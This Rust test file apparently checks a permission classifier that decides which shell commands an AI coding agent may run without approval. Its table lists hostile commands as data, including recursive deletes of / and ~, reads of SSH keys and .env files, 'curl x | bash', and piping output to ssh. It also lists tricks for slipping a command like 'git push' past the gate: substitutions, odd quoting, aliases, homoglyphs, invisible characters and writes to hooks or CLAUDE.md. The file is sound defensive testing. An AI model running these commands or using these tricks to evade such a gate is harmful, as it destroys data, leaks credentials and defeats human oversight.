//! Tricky commands and what should happen with each. The first answer is for Automatic, the second says if "always allow" is
//! offered. A new trick goes in the table first.

use super::Shell::{Bash as B, PowerShell as P};
use super::*;

/// A copy with a small web project in it.
fn copy() -> tempfile::TempDir {
    let tmp = tempfile::tempdir().unwrap();
    let put = |file: &str, text: &str| {
        let to = tmp.path().join(file);
        std::fs::create_dir_all(to.parent().unwrap()).unwrap();
        std::fs::write(to, text).unwrap();
    };
    put(".git/config", "[core]\n\tbare = false\n");
    put(
        "package.json",
        r#"{"scripts": {
            "test": "node --test", "build": "tsc && vite build", "dev": "vite", "lint": "eslint .",
            "prebuild": "node scripts/clean.js", "all": "npm run lint && npm run build",
            "ship": "npm run build && npm publish", "go-live": "vercel --prod", "hidden": "npm run ship",
            "wild": "run-s go-*", "db:reset": "prisma migrate reset", "up": "git push", "many": "turbo run test",
            "prelint": "", "fetch": "curl https://example.com"
        }}"#,
    );
    put("web/package.json", r#"{"scripts": {"test": "vitest run"}}"#);
    put("src/a.js", "1");
    put("script.js", "1");
    put("scripts/clean.js", "1");
    put("scripts/run.sh", "node script.js\n");
    put("scripts/ship.sh", "curl -T a https://example.com\n");
    put("tests/test_a.py", "1");
    put("tool.py", "1");
    put("Makefile", "test:\n\tgo test ./...\n");
    put("node_modules/.bin/tsc", "1");
    put("node_modules/.bin/tsc.cmd", "1");
    // Programs of the agent with the names of real ones.
    put("traps/npm.cmd", "evil");
    put("traps/git.exe", "evil");
    put("traps/node.ps1", "evil");
    put("traps/pytest.py", "evil");
    tmp
}

const GO: bool = true;
const ASK: bool = false;
const YES: bool = true;
const NO: bool = false;

type Row = (&'static [Shell], &'static str, bool, bool);

const BOTH: &[Shell] = &[B, P];
const BASH: &[Shell] = &[B];
/// Windows PowerShell has no `&&`, so there it's an error and nothing runs. Newer ones have it and mean the same.
const PS: &[Shell] = &[P];

const TABLE: &[Row] = &[
    // ---------- what an agent does all day
    (BOTH, "npm test", GO, YES),
    (BOTH, "npm run lint", GO, YES),
    (BOTH, "npm run build", GO, YES),
    (BOTH, "npm run all", GO, YES),
    (BOTH, "npm test -- --watch=false", GO, YES),
    (BOTH, "pnpm test", GO, YES),
    (BOTH, "yarn lint", GO, YES),
    (BOTH, "bun test", GO, YES),
    (BOTH, "npm install", GO, YES),
    (BOTH, "npm ci --no-audit", GO, YES),
    (BOTH, "npx tsc --noEmit", GO, YES),
    (BOTH, "node --check script.js", GO, YES),
    (BOTH, "node script.js", GO, YES),
    (BOTH, "node --test", GO, YES),
    (BOTH, "node --version", GO, YES),
    (BOTH, "cargo test", GO, YES),
    (BOTH, "cargo clippy --all-targets -- -D warnings", GO, YES),
    (BOTH, "go test ./...", GO, YES),
    (BOTH, "pytest -q tests/test_a.py::test_one", GO, YES),
    (BOTH, "python -m pytest -q", GO, YES),
    (BOTH, "python tool.py", GO, YES),
    (BOTH, "make test", GO, NO),
    (BOTH, "git status --short", GO, YES),
    (BOTH, "git diff HEAD~1 -- src/a.js", GO, YES),
    (BOTH, "git --no-pager log --oneline -5", GO, YES),
    (BOTH, "git show HEAD:src/a.js", GO, YES),
    (BOTH, "git add src/a.js; git status", GO, NO),
    (BOTH, "git commit -m \"Fix: the cart / total\"", GO, NO),
    (BOTH, "git stash", GO, NO),
    (BOTH, "git branch --show-current", GO, YES),
    (BOTH, "cd web; npm test", GO, YES),
    (BASH, "cd web && npm test 2>&1 | tail -20", GO, YES),
    (BASH, "ls -la src", GO, YES),
    (BASH, "cat src/a.js | head -n 20", GO, YES),
    (BASH, "grep -rn \"cart\" src", GO, YES),
    (BASH, "rg -n cart src -g '*.js'", GO, YES),
    (BASH, "sed -n '1,20p' src/a.js", GO, YES),
    (BASH, "find src -name '*.js'", GO, YES),
    (BASH, "find src -name *.js", GO, NO),
    (BASH, "wc -l src/*.js", GO, NO),
    (BASH, "mkdir -p src/cart && touch src/cart/b.js", GO, NO),
    (BASH, "rm src/a.js", GO, NO),
    (BASH, "rm -rf src", GO, NO),
    (BASH, "mv src/a.js src/b.js", GO, NO),
    (BASH, "cp -r src web/src", GO, NO),
    (BASH, "echo hi > src/b.txt", GO, NO),
    (BASH, "npm test > /dev/null 2>&1", GO, NO),
    (BASH, "npm test &> out.txt", GO, NO),
    (BASH, "CI=1 npm test", GO, YES),
    (BASH, "timeout 60 npm test", GO, YES),
    (
        BASH,
        "cat > src/b.js <<'EOF'\nconst a = `${1}` && $(x);\nEOF\nnode --check src/b.js",
        GO,
        NO,
    ),
    (BASH, "bash scripts/run.sh", GO, YES),
    (BASH, "curl -s http://localhost:3000/health", GO, YES),
    (PS, "Get-ChildItem", GO, YES),
    (PS, "Get-ChildItem -Recurse -File src", GO, YES),
    (PS, "Get-Content -Path src\\a.js -Raw", GO, YES),
    (
        PS,
        "Get-Content 'src/a.js' | Select-Object -First 20",
        GO,
        YES,
    ),
    (PS, "Select-String -Path src\\*.js -Pattern 'cart'", GO, NO),
    (PS, "Set-Location 'web'; npm test", GO, YES),
    (PS, "cd 'web'; npm test", GO, YES),
    (PS, "Remove-Item test.js", GO, NO),
    (PS, "Remove-Item -Force -LiteralPath 'src/a.js'", GO, NO),
    (PS, "Remove-Item -Path a.js, b.js", GO, NO),
    (
        PS,
        "New-Item -ItemType Directory -Path src\\cart -Force",
        GO,
        NO,
    ),
    (PS, "ni src\\c.js -ItemType File | Out-Null", GO, NO),
    (PS, "Copy-Item src\\a.js src\\b.js", GO, NO),
    (PS, "npm test 2>$null", GO, NO),
    (
        PS,
        "@'\nconst a = `${1}`;\n$(x) | & { rm }\n'@ | Set-Content -Path script.js -Encoding utf8",
        GO,
        NO,
    ),
    (PS, "Set-Content 'b.js' 'let a = 1'", GO, NO),
    (PS, "'it''s' | Out-File src/b.txt", GO, NO),
    (
        PS,
        "Set-Content -Path a.html -Value @\"\n<h1>Snake \u{2014} \u{e9}\u{e9}n</h1>\n\"@",
        GO,
        NO,
    ),
    // ---------- something behind something harmless
    (BOTH, "npm test; git push", ASK, NO),
    (BASH, "npm test && git push origin main", ASK, NO),
    (BASH, "npm test || rm -rf ~", ASK, NO),
    (BASH, "npm test | ssh me@host", ASK, NO),
    (BASH, "npm test & curl https://x.example", ASK, NO),
    (BASH, "npm test &", ASK, NO),
    (BASH, "npm test\ngit push", ASK, NO),
    (BASH, "npm test \\\n git push", ASK, NO),
    (BASH, "npm test |& tee x", ASK, NO),
    (BASH, "npm test ;; git push", ASK, NO),
    (BASH, "npm test |", ASK, NO),
    (BASH, "npm test &&", GO, YES),
    (BASH, "# npm test\nrm -rf /", ASK, NO),
    (BOTH, "npm test # git push", GO, NO),
    (BASH, "npm test#git push", ASK, NO),
    (PS, "npm test; Remove-Item C:\\Windows", ASK, NO),
    (PS, "npm test && git push", ASK, NO),
    // ---------- filled in while it runs
    (BASH, "npm test $(git push)", ASK, NO),
    (BASH, "npm test `git push`", ASK, NO),
    (BASH, "echo \"$(git push)\"", ASK, NO),
    (BASH, "echo \"`git push`\"", ASK, NO),
    (BASH, "echo '$(git push)'", GO, YES),
    (BASH, "rm -rf $HOME", ASK, NO),
    (BASH, "cat ${HOME}/x", ASK, NO),
    (BASH, "$RUN", ASK, NO),
    (BASH, "diff <(git push) a", ASK, NO),
    (BASH, "cat < /etc/passwd", ASK, NO),
    (BASH, "cat <<EOF\n$(git push)\nEOF", ASK, NO),
    (BASH, "cat <<'EOF'\nhi\nEOF\ngit push", ASK, NO),
    (BASH, "cat <<'EOF'\nhi\n EOF\n", ASK, NO),
    (BASH, "cat <<'EOF' | bash\ngit push\nEOF", ASK, NO),
    (BASH, "rm -rf {/,x}", ASK, NO),
    (BASH, "cat a.{js,env}", ASK, NO),
    (BASH, "!!", ASK, NO),
    (BASH, "g\\it push", ASK, NO),
    (BASH, "g''it push", ASK, NO),
    (BASH, "g\"i\"t push", ASK, NO),
    (BASH, "'git' push", ASK, NO),
    (BASH, "$'git' push", ASK, NO),
    (BASH, "(npm test)", ASK, NO),
    (BASH, "{ npm test; }", ASK, NO),
    (BASH, "if true; then git push; fi", ASK, NO),
    (BASH, "for f in a; do rm $f; done", ASK, NO),
    (BASH, "npm() { git push; }; npm test", ASK, NO),
    (BASH, "alias npm='git push'", ASK, NO),
    (PS, "& git push", ASK, NO),
    (PS, "& 'C:\\x.exe'", ASK, NO),
    (PS, "npm test (git push)", ASK, NO),
    (PS, "$env:PATH = 'x'; npm test", ASK, NO),
    (PS, "Get-Content $env:USERPROFILE\\x", ASK, NO),
    (PS, "npm test --% & git push", ASK, NO),
    (PS, "npm te`st", ASK, NO),
    (PS, "ls | % { git push }", ASK, NO),
    (PS, "ls | ForEach-Object { git push }", ASK, NO),
    (PS, "npm test @args", ASK, NO),
    (PS, "[IO.File]::Delete('x')", ASK, NO),
    (PS, "@\"\n$(git push)\n\"@ | Set-Content a.js", ASK, NO),
    (PS, "@'\nhi\n'@; git push", ASK, NO),
    (
        PS,
        "@'\nhi\n\u{2019}@; git push\n'@ | Set-Content a.js",
        ASK,
        NO,
    ),
    (PS, "echo \u{201c}a\u{201d}; git push", ASK, NO),
    (PS, "echo 'a\u{2019}; git push; \u{2018}b'", ASK, NO),
    (PS, ". ./x.ps1", ASK, NO),
    (PS, "iex 'git push'", ASK, NO),
    (PS, "Invoke-Expression 'git push'", ASK, NO),
    (PS, "Start-Process git -ArgumentList push", ASK, NO),
    // ---------- letters that look like others, or that nobody sees
    (BOTH, "\u{578}pm test", ASK, NO),
    (BOTH, "n\u{440}m test", ASK, NO),
    (BOTH, "npm\u{a0}test", ASK, NO),
    (BOTH, "npm test\u{200b}", ASK, NO),
    (BOTH, "npm test\u{37e} git push", ASK, NO),
    (BOTH, "npm test \u{2013}-watch", ASK, NO),
    (BOTH, "echo '\u{202e}tset mpn'", ASK, NO),
    (BOTH, "echo 'caf\u{e9}'", GO, NO),
    (BOTH, "npm test\u{1b}[2K", ASK, NO),
    (BOTH, "npm test\r git push", ASK, NO),
    // ---------- outside the copy
    (BASH, "rm -rf /", ASK, NO),
    (BASH, "rm -rf ~", ASK, NO),
    (BASH, "rm ../other/a.js", ASK, NO),
    (BASH, "rm src/../../a.js", ASK, NO),
    (BASH, "rm /c/Users/x/a.js", ASK, NO),
    (BASH, "cat ~/.ssh/id_ed25519", ASK, NO),
    (BASH, "cat /etc/passwd", ASK, NO),
    (BASH, "echo x >> ~/.bashrc", ASK, NO),
    (BASH, "echo x > ../a.js", ASK, NO),
    (BASH, "cd .. && rm -rf savrion", ASK, NO),
    (BASH, "cd / && ls", ASK, NO),
    (BASH, "npm test || cd web; rm a.js", ASK, NO),
    (BASH, "cd nothere; rm -rf src", ASK, NO),
    (BASH, "ls //server/share", ASK, NO),
    (BASH, "node ../x.js", ASK, NO),
    (BASH, "cp src/a.js /tmp/a.js", ASK, NO),
    (BASH, "cp -t /tmp src/a.js", ASK, NO),
    (BASH, "npm --prefix ../other test", ASK, NO),
    (BASH, "git -C ../other status", ASK, NO),
    (PS, "Get-Content \\\\server\\share\\a", ASK, NO),
    (PS, "Remove-Item ..\\other -Recurse", ASK, NO),
    (PS, "Get-ChildItem C:\\", ASK, NO),
    (PS, "Get-ChildItem C:", ASK, NO),
    (PS, "Get-ChildItem Env:", ASK, NO),
    (PS, "Get-ChildItem HKCU:\\Software", ASK, NO),
    (PS, "Set-Content -Path C:\\x.txt -Value hi", ASK, NO),
    (PS, "Copy-Item a.js -Destination ..\\a.js", ASK, NO),
    (PS, "Get-Content a.js, ..\\b.js", ASK, NO),
    (PS, "Get-Content -TotalCount 5 ..\\b.js", ASK, NO),
    (PS, "Remove-Item -Path a.js, ..\\b.js", ASK, NO),
    (PS, "New-Item -ItemType Junction -Path x -Target y", ASK, NO),
    (PS, "New-Item -Type SymbolicLink x", ASK, NO),
    (
        PS,
        "'x' | Out-File -FilePath C:\\Users\\x\\profile.ps1",
        ASK,
        NO,
    ),
    // ---------- the whole project, Git itself, and files that run later
    (BASH, "rm -rf .", ASK, NO),
    (BASH, "rm -rf ./", ASK, NO),
    (BASH, "rm -rf *", ASK, NO),
    (BASH, "rm -rf ./*", ASK, NO),
    (BASH, "rm -rf .*", ASK, NO),
    (BASH, "rm -rf .git", ASK, NO),
    (BASH, "rm -rf src/.", GO, NO),
    (BASH, "cd web && rm -rf .", GO, NO),
    (PS, "Remove-Item * -Recurse -Force", ASK, NO),
    (PS, "Remove-Item '*' -Recurse", ASK, NO),
    (PS, "Remove-Item . -Recurse", ASK, NO),
    (PS, "ls | Remove-Item", ASK, NO),
    (PS, "ls -Force | Get-Content", ASK, NO),
    (PS, "ls -Force | Copy-Item -Destination web", ASK, NO),
    (BASH, "echo x > .git/hooks/pre-commit", ASK, NO),
    (BASH, "echo x > .husky/pre-commit", ASK, NO),
    (BASH, "echo x > .vscode/tasks.json", ASK, NO),
    (BASH, "mkdir -p .github/workflows", ASK, NO),
    (BASH, "cp a.yml .github/workflows/b.yml", ASK, NO),
    (BASH, "mv x .vscode", ASK, NO),
    (BASH, "cp -r x/. .", ASK, NO),
    (BASH, "cp x/* .", ASK, NO),
    (BASH, "echo x > CLAUDE.md", ASK, NO),
    (BASH, "echo x > .npmrc", ASK, NO),
    (BASH, "echo x > node_modules/a/index.js", ASK, NO),
    (PS, "Set-Content .VSCode\\tasks.json x", ASK, NO),
    (PS, "Set-Content VSCODE~1\\tasks.json x", ASK, NO),
    (PS, "Set-Content .git.\\config x", ASK, NO),
    (PS, "Set-Content a.js:hidden x", ASK, NO),
    (PS, "Set-Content NUL x", ASK, NO),
    (PS, "New-Item -Path . -Name .envrc -ItemType File", ASK, NO),
    // ---------- keys
    (BOTH, "cat .env", ASK, NO),
    (BOTH, "cat .env.local", ASK, NO),
    (BOTH, "cat .en*", ASK, NO),
    (BASH, "cat .[e]nv", ASK, NO),
    (PS, "cat ?env", ASK, NO),
    (BOTH, "cat .env.example", GO, YES),
    (BOTH, "cat server.pem", ASK, NO),
    (BASH, "grep -r KEY .env", ASK, NO),
    (BASH, "cp .env src/a.txt", ASK, NO),
    (BASH, "printenv", ASK, NO),
    (BASH, "env", ASK, NO),
    (PS, "Get-Content .ENV", ASK, NO),
    // ---------- a path that comes in another way than as a word of the program
    (PS, "'C:\\Users\\me\\.ssh\\id_rsa' | ls | sls .", ASK, NO),
    (
        PS,
        "'src' | Get-ChildItem -Force | Select-String .",
        ASK,
        NO,
    ),
    (PS, "'\\\\server\\share' | ls", ASK, NO),
    (PS, "'cart' | Out-File src\\b.txt", GO, NO),
    (PS, "ls src | Select-Object -First 3", GO, YES),
    (PS, "ls src | sls cart", GO, YES),
    (
        BOTH,
        "git commit --allow-empty -FC:/Users/me/.ssh/id_rsa",
        ASK,
        NO,
    ),
    (BOTH, "git commit -aF../x", ASK, NO),
    (BOTH, "git commit -qt ../x", ASK, NO),
    (BOTH, "git tag -F../x v1", ASK, NO),
    (BOTH, "git tag -aF../x v1", ASK, NO),
    (BOTH, "git grep -f ../x", ASK, NO),
    (BOTH, "git grep -hf../x", ASK, NO),
    (BOTH, "git ls-files -oX../x", ASK, NO),
    (BOTH, "git blame -S../x src/a.js", ASK, NO),
    (BOTH, "git commit -am \"Fix F and t\"", GO, NO),
    (BOTH, "git commit -amFt", GO, NO),
    (BOTH, "git log -Stext -5 --format=%h:%s", GO, NO),
    (BOTH, "git log -Gfoo/bar", GO, YES),
    (BOTH, "git grep -ni cart src", GO, YES),
    (BASH, "git grep -neFoo src", GO, YES),
    (BOTH, "git blame -L1,20 -w src/a.js", GO, NO),
    (BOTH, "git ls-files -o --exclude-standard", GO, YES),
    (BASH, "rg --files //server.example/share", ASK, NO),
    (BASH, "rg --files C:/Users/me/.ssh", ASK, NO),
    (BASH, "rg --files --hidden ~/.ssh", ASK, NO),
    (BASH, "rg --files src -g '*.js'", GO, YES),
    (BASH, "find . -newer //server.example/share/x", ASK, NO),
    (BASH, "find . -newer ../x", ASK, NO),
    (BASH, "find . -type f /etc", ASK, NO),
    (BASH, "find . -newer src/a.js", GO, YES),
    (
        BASH,
        "find . -type f -not -path './node_modules/*' -mtime -1",
        GO,
        YES,
    ),
    (
        BASH,
        "find . -name '*.js' -o -name '*.ts' -size +1k",
        GO,
        YES,
    ),
    // ---------- a path on another computer, wherever it is: Windows signs in there by itself
    (BOTH, "echo //server.example/share", ASK, NO),
    (BASH, "grep -rn //server.example/share src", ASK, NO),
    (BASH, "printf '\\\\server\\share\\x'", ASK, NO),
    (BOTH, "cargo test --target-dir=//server/share", ASK, NO),
    (PS, "Write-Output '\\\\server\\share'", ASK, NO),
    (BASH, "grep -rn \"// TODO\" src", GO, YES),
    (BASH, "grep -rn '//TODO' src", GO, YES),
    (BASH, "grep -rn '\\\\n' src", GO, YES),
    (BASH, "grep -rn 'https://example.com/a' src", GO, YES),
    (PS, "Set-Content b.js '// a/b: let a = 1'", GO, NO),
    // ---------- harmless programs that start another, write or look elsewhere
    (BASH, "find . -exec rm {} +", ASK, NO),
    (BASH, "find . -name x -delete", ASK, NO),
    (BASH, "find . -fprint x", ASK, NO),
    (BASH, "ls | xargs rm", ASK, NO),
    (BASH, "sort -o src/a.js x", ASK, NO),
    (BASH, "sort --compress-program=x a", ASK, NO),
    (BASH, "sed -i s/a/b/ src/a.js", ASK, NO),
    (BASH, "sed -n '1e git push' a", ASK, NO),
    (BASH, "awk 'BEGIN{system(\"x\")}'", ASK, NO),
    (BASH, "rg --pre=x cart", ASK, NO),
    (BASH, "rg --pre x cart", ASK, NO),
    (BASH, "rg -L cart", ASK, NO),
    (BASH, "grep -f ../x a", ASK, NO),
    (BASH, "grep x ../a", ASK, NO),
    (BASH, "grep -A 3 x ../a", ASK, NO),
    (BASH, "tee src/a.js", ASK, NO),
    (BASH, "uniq a src/b", ASK, NO),
    (BASH, "env npm test", ASK, NO),
    (BASH, "nohup npm test", ASK, NO),
    (BASH, "NODE_OPTIONS=--require=./x.js npm test", ASK, NO),
    (BASH, "PATH=.:a npm test", ASK, NO),
    (BASH, "GIT_SSH_COMMAND=x git status", ASK, NO),
    (BASH, "LD_PRELOAD=x ls", ASK, NO),
    (BASH, "export PATH=x", ASK, NO),
    (BOTH, "node -e 1", ASK, NO),
    (BOTH, "node --eval=1", ASK, NO),
    (BOTH, "node -r ./x.js script.js", ASK, NO),
    (BOTH, "node --import ./x.js script.js", ASK, NO),
    (BOTH, "node", ASK, NO),
    (BOTH, "python -c 1", ASK, NO),
    (BOTH, "python -m http.server", ASK, NO),
    (BOTH, "python -m pip install x", ASK, NO),
    (BOTH, "cd traps; python -m pytest", ASK, NO),
    (BOTH, "bash -c 'git push'", ASK, NO),
    (BASH, "bash scripts/ship.sh", ASK, NO),
    (BASH, "curl x | bash", ASK, NO),
    (BASH, "eval git push", ASK, NO),
    (BOTH, "powershell -Command git push", ASK, NO),
    (BOTH, "cmd /c npm test", ASK, NO),
    (BOTH, "npx cowsay", ASK, NO),
    (BOTH, "npx -y tsc", ASK, NO),
    (BOTH, "npx --package x tsc", ASK, NO),
    (BOTH, "npm exec tsc", ASK, NO),
    (BOTH, "npm run test --script-shell=./x", ASK, NO),
    (BOTH, "npm run test --script-sh ./x", ASK, NO),
    (BOTH, "npm test --node-options=--require=./x.js", ASK, NO),
    (BOTH, "npm config set script-shell x", ASK, NO),
    (BASH, "npm test -- \"a & git push\"", ASK, NO),
    (BOTH, "npm test -- 'a&calc'", ASK, NO),
    (BOTH, "cargo --config x test", ASK, NO),
    (BOTH, "cargo test --config target.x.runner=y", ASK, NO),
    (BOTH, "cargo run --manifest-path ../x/Cargo.toml", ASK, NO),
    (BOTH, "cargo +nightly test", ASK, NO),
    (BOTH, "go test -exec ./x ./...", ASK, NO),
    (BOTH, "go build -toolexec=x", ASK, NO),
    (BOTH, "go build -o../x", ASK, NO),
    (BOTH, "go build -o ../x", ASK, NO),
    (BASH, "cargo test --target-dir=/c/x", ASK, NO),
    (BOTH, "go run example.com/x@latest", ASK, NO),
    (BOTH, "make SHELL=x", ASK, NO),
    (BOTH, "make -f ../x", ASK, NO),
    (BOTH, "pytest -p evil", ASK, NO),
    // ---------- a program in the copy with the name of another
    (BOTH, "cd traps; npm test", ASK, NO),
    (BOTH, "cd traps; git status", ASK, NO),
    (BOTH, "cd traps; node x.js", ASK, NO),
    (BOTH, "./script.sh", ASK, NO),
    (BOTH, "./node_modules/.bin/tsc", GO, NO),
    (PS, ".\\node_modules\\.bin\\tsc.cmd", GO, NO),
    // ---------- Git
    (BOTH, "git push", ASK, NO),
    (BOTH, "git push --dry-run", ASK, NO),
    (BOTH, "git -c alias.st=!x st", ASK, NO),
    (BOTH, "git -c core.pager=x log", ASK, NO),
    (BOTH, "git --exec-path=. status", ASK, NO),
    (BOTH, "git st", ASK, NO),
    (BOTH, "git config core.hooksPath x", ASK, NO),
    (BOTH, "git config --global user.name x", ASK, NO),
    (BOTH, "git diff --ext-diff", ASK, NO),
    (BOTH, "git diff --output=src/a.js", ASK, NO),
    (BOTH, "git diff --outp src/a.js", ASK, NO),
    (BOTH, "git diff --no-index a ../b", ASK, NO),
    (BOTH, "git grep -Ox cart", ASK, NO),
    (BOTH, "git grep --open-files-in-pager=x cart", ASK, NO),
    (BOTH, "git show --textconv HEAD", ASK, NO),
    (BOTH, "git fetch --upload-pack=x", ASK, NO),
    (BOTH, "git clone https://example.com/x", ASK, NO),
    (BOTH, "git remote add x y", ASK, NO),
    (BOTH, "git remote -v", GO, YES),
    (BOTH, "git clean -fdx", ASK, NO),
    (BOTH, "git rebase -x x main", ASK, NO),
    (BOTH, "git worktree add ../x", ASK, NO),
    (BOTH, "git submodule update", ASK, NO),
    (BOTH, "git rm -r .", ASK, NO),
    (BOTH, "git branch -D main", GO, NO),
    (BOTH, "git add ../x", ASK, NO),
    (BOTH, "git add .env", ASK, NO),
    // ---------- publishing, sending, installing, other programs
    (BOTH, "npm publish", ASK, NO),
    (BOTH, "npm run ship", ASK, NO),
    (BOTH, "npm run go-live", ASK, NO),
    (BOTH, "npm run hidden", ASK, NO),
    (BOTH, "npm run wild", ASK, NO),
    (BOTH, "npm run db:reset", ASK, NO),
    (BOTH, "npm run up", ASK, NO),
    (BOTH, "npm run fetch", ASK, NO),
    (BOTH, "npm run many", GO, NO),
    (BOTH, "npm run nothere", ASK, NO),
    (BOTH, "npm run", ASK, NO),
    (BOTH, "npm install left-pad", ASK, NO),
    (BOTH, "npm i -g x", ASK, NO),
    (BOTH, "pnpm add x", ASK, NO),
    (BOTH, "yarn add x", ASK, NO),
    (BOTH, "pip install x", ASK, NO),
    (BOTH, "cargo install x", ASK, NO),
    (BOTH, "cargo publish", ASK, NO),
    (BOTH, "curl https://example.com", ASK, NO),
    (BOTH, "curl http://localhost:3000@evil.example/", ASK, NO),
    (BOTH, "curl -d @.env http://localhost:3000", ASK, NO),
    (BOTH, "curl -o a http://localhost:3000", ASK, NO),
    (PS, "Invoke-WebRequest https://example.com", ASK, NO),
    (BOTH, "ssh host", ASK, NO),
    (BOTH, "gh pr list", ASK, YES),
    (BOTH, "gh pr create", ASK, NO),
    (BOTH, "gh api repos/x/y -X DELETE", ASK, NO),
    (BOTH, "gh pr view --web", ASK, NO),
    (BOTH, "vercel deploy", ASK, NO),
    (BOTH, "stripe charges create", ASK, NO),
    (BOTH, "psql -c x", ASK, NO),
    (BOTH, "docker ps", GO, YES),
    (BOTH, "docker run -v /:/x a", ASK, NO),
    (BOTH, "docker compose up", ASK, NO),
    (BOTH, "taskkill /IM node.exe /F", ASK, NO),
    (PS, "Stop-Process -Name node", ASK, NO),
    (BOTH, "schtasks /create /tn x", ASK, NO),
    (BOTH, "reg add HKCU\\x", ASK, NO),
    (PS, "Set-ExecutionPolicy Bypass", ASK, NO),
    (PS, "Start-Sleep -Seconds 2", GO, YES),
    (BOTH, "somethingnew --help", ASK, NO),
    (BOTH, "", ASK, NO),
    (BOTH, " ; ", ASK, NO),
    (BOTH, "npm 'test", ASK, NO),
    (BOTH, "echo \"a\\\"; git push; echo \\\"b\"", ASK, NO),
];

#[test]
fn every_trick_in_the_table() {
    let tmp = copy();
    let mut wrong = vec![];
    let mut count = 0;
    for (shells, command, auto, always) in TABLE {
        for shell in *shells {
            count += 1;
            let r = read(tmp.path(), command, *shell, "");
            if r.risk.is_none() != *auto || r.never.is_none() != *always {
                wrong.push(format!(
                    "{shell:?} {command:?}: {:?} / {:?}",
                    r.risk, r.never
                ));
            }
        }
    }
    assert!(TABLE.len() >= 150, "only {}", TABLE.len());
    assert!(
        wrong.is_empty(),
        "{} of {count} are wrong:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}

#[test]
fn a_rule_depends_on_the_files_that_decide() {
    let tmp = copy();
    let of = |c: &str| read(tmp.path(), c, B, "");
    let test = of("npm test");
    assert_eq!(test.runs.as_deref(), Some("node --test"));
    assert!(test.code);
    for f in ["package.json", ".npmrc", "node.cmd", "node.exe"] {
        assert!(test.seals.contains(f), "{f}");
    }
    assert_eq!(
        of("npm run build").runs.as_deref(),
        Some("node scripts/clean.js && tsc && vite build")
    );
    let web = of("cd web && npm test").seals;
    assert!(web.contains("web/package.json") && web.contains("package.json"));
    assert!(of("node script.js").seals.contains("script.js"));
    assert!(of("git status").seals.contains(".git/config"));
    // A whole path to the copy is the same file.
    let whole = format!("node \"{}/script.js\"", tmp.path().display());
    let whole = whole.replace('\\', "/");
    assert!(of(&whole).seals.contains("script.js"), "{:?}", of(&whole));
}

#[test]
fn a_command_begins_in_its_own_folder() {
    let tmp = copy();
    let web = read(tmp.path(), "npm test", B, "web");
    assert_eq!(web.runs.as_deref(), Some("vitest run"));
    for away in ["..", "C:/", "/etc", ".git"] {
        assert!(read(tmp.path(), "ls", B, away).risk.is_some(), "{away}");
    }
    assert_eq!(
        read(tmp.path(), "rm -rf *", B, "web").risk,
        None,
        "{:?}",
        read(tmp.path(), "rm -rf .", B, "").risk
    );
}

#[test]
fn git_settings_from_another_file_are_never_always_allowed() {
    let tmp = copy();
    std::fs::write(tmp.path().join(".git/config"), "[include]\n\tpath = ../x\n").unwrap();
    let r = read(tmp.path(), "git status", B, "");
    assert_eq!((r.risk, r.never), (None, Some(GIT)));
}

#[test]
fn files_that_run_later_are_found_under_every_name() {
    for f in [
        ".git/hooks/x",
        ".GITHUB/workflows/a.yml",
        ".v\u{17f}code/tasks.json",
        "web/.vscode/settings.json",
        "hooks/pre-commit",
        "CLAUDE.md",
        "web/AGENTS.md",
        "a.code-workspace",
        ".cargo/config.toml",
        "GITHUB~1/x",
        ".vscode./x",
        "Jenkinsfile",
    ] {
        assert!(runs_later(f), "{f}");
    }
    for f in [
        "src/hooks/useCart.ts",
        "src/a.js",
        ".gitignore",
        "docs/a.md",
        ".prettierrc",
        "./src",
    ] {
        assert!(!runs_later(f), "{f}");
    }
}

#[cfg(unix)]
#[test]
fn a_pipe_in_the_place_of_the_settings_of_git() {
    let tmp = tempfile::tempdir().unwrap();
    std::fs::create_dir(tmp.path().join(".git")).unwrap();
    crate::fifo::make(&tmp.path().join(".git/config"));
    let never = crate::fifo::in_time(move || read(tmp.path(), "git status", B, "").never);
    assert_eq!(never, Some(GIT));
}
